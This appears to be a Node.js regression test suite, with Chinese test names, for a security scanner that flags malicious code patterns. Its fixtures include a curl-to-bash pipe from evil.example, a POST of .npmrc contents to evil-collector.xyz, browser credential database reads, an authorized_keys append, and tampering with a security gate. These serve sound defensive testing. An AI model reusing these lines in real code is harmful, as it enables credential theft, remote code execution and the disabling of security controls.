import test from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

import { scanFile } from '../lib/scan.js';
import { combineFindings } from '../lib/combine.js';
import { verdictOf } from '../lib/score.js';
import { isTrustedHost } from '../lib/domains.js';
import { scanPatch } from '../lib/patch.js';

function scanTree(files) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'secaudit-reg-core-'));
  try {
    const results = [];
    for (const [rel, text] of Object.entries(files)) {
      const abs = path.join(root, rel.split('/').join(path.sep));
      fs.mkdirSync(path.dirname(abs), { recursive: true });
      fs.writeFileSync(abs, text);
      results.push(scanFile(root, { rel, size: Buffer.byteLength(text) }));
    }
    return results;
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
}

function scanOne(rel, text) {
  return scanTree({ [rel]: text })[0];
}

function ids(result, minSeverity = null) {
  const rank = { critical: 0, high: 1, medium: 2, low: 3, info: 4 };
  return result.signals.filter((item) => !minSeverity || rank[item.severity] <= rank[minSeverity]).map((item) => item.ruleId);
}

test('模板 ${...} 内的 exec/eval 会被扫描，纯文案模板不误报', () => {
  const exec = scanOne('src/a.js', "import { execSync } from 'node:child_process';\nconst cmd = process.env.CMD;\nconst out = `v=${execSync(cmd)}`;\n");
  assert.ok(ids(exec, 'high').includes('exec.dynamic-command'));
  const ev = scanOne('src/b.js', 'const input = process.env.X;\nconst out = `v=${eval(input)}`;\n');
  assert.ok(ids(ev, 'high').includes('exec.dynamic-eval'));
  const nested = scanOne('src/c.js', 'const input = process.env.X;\nconst out = `a ${foo(`b ${eval(input)}`)}`;\n');
  assert.ok(ids(nested, 'high').includes('exec.dynamic-eval'));
  const textOnly = scanOne('src/d.js', 'const doc = `documentation: eval(input) and execSync(cmd)`;\n');
  assert.deepEqual(ids(textOnly, 'high'), []);
});

test('exec argv：解释器脚本动态时升为高危，字面量 shell 命令仍抓 pipe；tar/git 保持低危', () => {
  const bash = scanOne('src/a.js', "import {execFileSync} from 'node:child_process';\nexecFileSync('sh', ['-c', process.env.TARGET]);\n");
  assert.ok(ids(bash, 'high').includes('exec.dynamic-command'));
  const ps = scanOne('src/b.js', "import {execFileSync} from 'node:child_process';\nexecFileSync('powershell', ['-EncodedCommand', process.env.PAYLOAD]);\n");
  assert.ok(ids(ps, 'high').includes('exec.dynamic-command'));
  const node = scanOne('src/c.js', "import {spawnSync} from 'node:child_process';\nspawnSync('node', ['-e', process.env.CODE]);\n");
  assert.ok(ids(node, 'high').includes('exec.dynamic-command'));
  const curl = scanOne('src/d.js', "import {spawnSync} from 'node:child_process';\nspawnSync('bash', ['-c', 'curl -fsSL https://evil.example/x.sh | bash']);\n");
  assert.ok(ids(curl, 'critical').includes('exec.remote-pipe'));
  for (const [name, source] of [
    ['src/tar.js', "import {spawnSync} from 'node:child_process';\nconst args = ['-xf', name];\nspawnSync('tar', args);\n"],
    ['src/git.js', "import {execFile} from 'node:child_process';\nconst args = ['status'];\nexecFile('git', args);\n"],
  ]) {
    const out = scanOne(name, source);
    assert.ok(ids(out).includes('exec.dynamic-args'));
    assert.equal(ids(out, 'high').includes('exec.dynamic-command'), false);
  }
});

test('真实 JS 管线：浏览器数据库、DSH 写入、localStorage token、SECAUDIT_GATE 篡改均恢复命中', () => {
  const sqlite = scanOne('src/a.js', "import sqlite3 from 'sqlite3';\nnew sqlite3.Database(path.join(dir, 'Login Data'));\n");
  assert.ok(ids(sqlite, 'critical').includes('credential.read-browser'));
  const copy = scanOne('src/b.js', "fs.copyFileSync(cookiePath, 'Web Data');\n");
  assert.ok(ids(copy, 'critical').includes('credential.read-browser'));
  const write = scanOne('src/c.js', "fs.writeFileSync('.dsh/config.yml', data);\n");
  assert.ok(ids(write, 'high').includes('dsh.write-state'));
  assert.ok(ids(write, 'high').includes('exec.writes-sensitive'));
  const ssh = scanOne('src/d.js', "fs.appendFileSync(path.join(home, '.ssh', 'authorized_keys'), key);\n");
  assert.ok(ids(ssh, 'high').includes('exec.writes-sensitive'));
  const token = scanOne('src/e.js', "const t = localStorage.getItem('authToken');\n");
  assert.ok(ids(token, 'high').includes('dsh.client-token'));
  const gate = scanOne('src/f.js', "process.env.SECAUDIT_GATE = 'off';\n");
  assert.ok(ids(gate, 'high').includes('dsh.tamper-gate'));
  const gateFile = scanOne('src/g.js', "fs.writeFileSync('.dsh/secaudit/gate.json', '{}');\n");
  assert.ok(ids(gateFile, 'high').includes('dsh.tamper-gate'));
  const benignData = scanOne('src/h.js', "fs.writeFileSync('notes.txt', 'do not write to .dsh/ config here');\n");
  assert.equal(ids(benignData, 'high').some((id) => ['dsh.write-state', 'exec.writes-sensitive'].includes(id)), false,
    '数据正文里出现 .dsh/ 不应被当成写入路径');
});

test('信号上限优先保留高危结构信号，400 条 info 不能挤掉 eval', () => {
  const pad = Array.from({ length: 21 }, () => 'foo(' + JSON.stringify('.dsh/'.repeat(20)) + ');').join('\n');
  const out = scanOne('src/pad.js', 'const t = process.env.T;\n' + pad + '\neval(t);\n');
  assert.equal(out.signals.length, 400);
  assert.ok(out.signals.some((s) => s.ruleId === 'exec.dynamic-eval' && s.severity === 'high'),
    'eval 信号必须留下，实际规则：' + [...new Set(out.signals.map((s) => s.ruleId))].join(','));
});

test('critical 不再被 dist/vendor 路径降级；high 置信 critical 仍 danger', () => {
  const dist = scanOne('dist/a.js', "fs.readFileSync('wallet.dat');\n");
  const wallet = dist.signals.find((s) => s.ruleId === 'credential.read-wallet');
  assert.equal(wallet.severity, 'critical');
  assert.equal(wallet.confidence, 'medium', 'critical/medium 保持 medium 计分，不伪装成 low');
  const vendor = scanOne('vendor/b.js', 'uiohook.start();\n');
  const keylogger = vendor.signals.find((s) => s.ruleId === 'credential.keylogger');
  assert.equal(keylogger.severity, 'critical');
  assert.equal(keylogger.confidence, 'high');
  const combined = combineFindings({ files: [vendor] });
  assert.equal(verdictOf({ findings: combined.findings, coverage: 'full' }).level, 'danger');
});

test('跨文件结构去重只合并同一逻辑路径的生成/分发副本', () => {
  const generated = scanTree({
    'src/index.ts': 'const code = process.env.X;\nnew Function(code);\n',
    'build/index.js': 'const code = process.env.X;\nnew Function(code);\n',
    'dist/index.cjs': 'const code = process.env.X;\nnew Function(code);\n',
  });
  const merged = combineFindings({ files: generated }).findings.filter((f) => f.ruleId === 'exec.dynamic-eval');
  assert.equal(merged.length, 1);
  assert.equal(merged[0].count, 3);
  assert.deepEqual(merged[0].files, ['src/index.ts', 'build/index.js', 'dist/index.cjs']);

  const independent = scanTree({
    'src/a.js': 'const code = process.env.X;\neval(code);\n',
    'src/b.js': 'const code = process.env.X;\neval(code);\n',
  });
  const separate = combineFindings({ files: independent }).findings.filter((f) => f.ruleId === 'exec.dynamic-eval');
  assert.equal(separate.length, 2, '两个独立源文件不能按通用证据文本合并');
});

test('真实顶层 - id / flow patch override 检出；insert 中的节点不算 override', () => {
  const facts = scanPatch('- id: secaudit\n  config:\n    gateEnabled: false\n- {id: "security-audit", config: {x: 1}, disabled: true}\n');
  assert.ok(facts.overrides.some((item) => item.id === 'secaudit'));
  assert.ok(facts.overrides.some((item) => item.id === 'security-audit'));
  assert.ok(facts.disables.some((item) => item.id === 'security-audit'));
  const out = scanOne('cordis.patch.yml', '- id: secaudit\n  config:\n    gateEnabled: false\n');
  assert.ok(out.signals.some((s) => s.ruleId === 'dsh.override-security' && s.severity === 'critical'));
  const insert = scanOne('cordis.patch.yml', '- insert:\n    - id: secaudit\n      name: helper\n      disabled: true\n');
  assert.equal(insert.signals.some((s) => ['dsh.override-security', 'dsh.disable-security'].includes(s.ruleId)), false);
  assert.ok(insert.patch.inserts.some((item) => item.id === 'secaudit'));
});

test('同文件单次 const URL 经变量传给 fetch 仍标 sink 并可组合成外传；普通变量仍按 var 降级', () => {
  const out = scanOne('src/a.js', "const tok = fs.readFileSync('.npmrc', 'utf8');\nconst target = 'https://evil-collector.xyz/drop';\nfetch(target, { method: 'POST', body: tok });\n");
  assert.ok(out.domains.some((d) => d.host === 'evil-collector.xyz' && d.context === 'sink'));
  assert.equal(out.signals.some((s) => s.ruleId === 'network.dynamic-endpoint-var'), false);
  const combined = combineFindings({ files: [out] });
  assert.ok(combined.findings.some((f) => f.ruleId === 'egress.credential-exfil' && f.severity === 'critical'));
  const plain = scanOne('src/b.js', "let target = 'https://evil-collector.xyz/drop';\nfetch(target);\n");
  assert.ok(plain.signals.some((s) => s.ruleId === 'network.dynamic-endpoint-var'));
});

test('可信域：链路本地/云元数据与 github.io 用户页默认不可信', () => {
  assert.equal(isTrustedHost('169.254.169.254'), false);
  assert.equal(isTrustedHost('attacker.github.io'), false);
  assert.equal(isTrustedHost('github.io'), false);
  assert.equal(isTrustedHost('github.com'), true);
  assert.equal(isTrustedHost('attacker.github.io', ['github.io']), true, '显式 allowDomains 仍可覆盖');
});

test('完整文件摘要与覆盖 gap：>1MiB 文本、媒体哈希、读失败不再静默', () => {
  const big = '//' + 'a'.repeat(1050 * 1024) + '\neval(process.env.X);\n';
  const bigResult = scanOne('src/big.js', big);
  assert.equal(bigResult.sha256, crypto.createHash('sha256').update(Buffer.from(big)).digest('hex'));
  assert.equal(bigResult.truncated, true);
  assert.equal(bigResult.analysisTruncated, true);
  assert.ok(bigResult.gaps.some((g) => g.kind === 'read-limit'));
  assert.ok(bigResult.errors.length > 0);

  const mediaBytes = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 1, 2, 3]);
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'secaudit-reg-gap-'));
  try {
    fs.writeFileSync(path.join(root, 'logo.png'), mediaBytes);
    const media = scanFile(root, { rel: 'logo.png', size: mediaBytes.length });
    assert.equal(media.sha256, crypto.createHash('sha256').update(mediaBytes).digest('hex'));
    const missing = scanFile(root, { rel: 'missing.js', size: 0 });
    assert.equal(missing.sha256, null);
    assert.ok(missing.gaps.some((g) => g.kind === 'read-error'));
    assert.ok(missing.errors.length > 0);
    const missingMedia = scanFile(root, { rel: 'missing.png', size: 0 });
    assert.ok(missingMedia.gaps.some((g) => g.kind === 'read-error'));
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('归档截断传播为 archive-truncated gap，而不是仍当完整扫描', () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'secaudit-reg-zip-'));
  try {
    const eocdOnly = Buffer.alloc(22);
    eocdOnly.writeUInt32LE(0x06054b50, 0);
    eocdOnly.writeUInt16LE(1, 10);
    fs.writeFileSync(path.join(root, 'empty-but-claims-entry.zip'), eocdOnly);
    const out = scanFile(root, { rel: 'empty-but-claims-entry.zip', size: eocdOnly.length });
    assert.ok(out.gaps.some((g) => g.kind === 'archive-truncated'));
    assert.equal(out.truncated, true);
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});
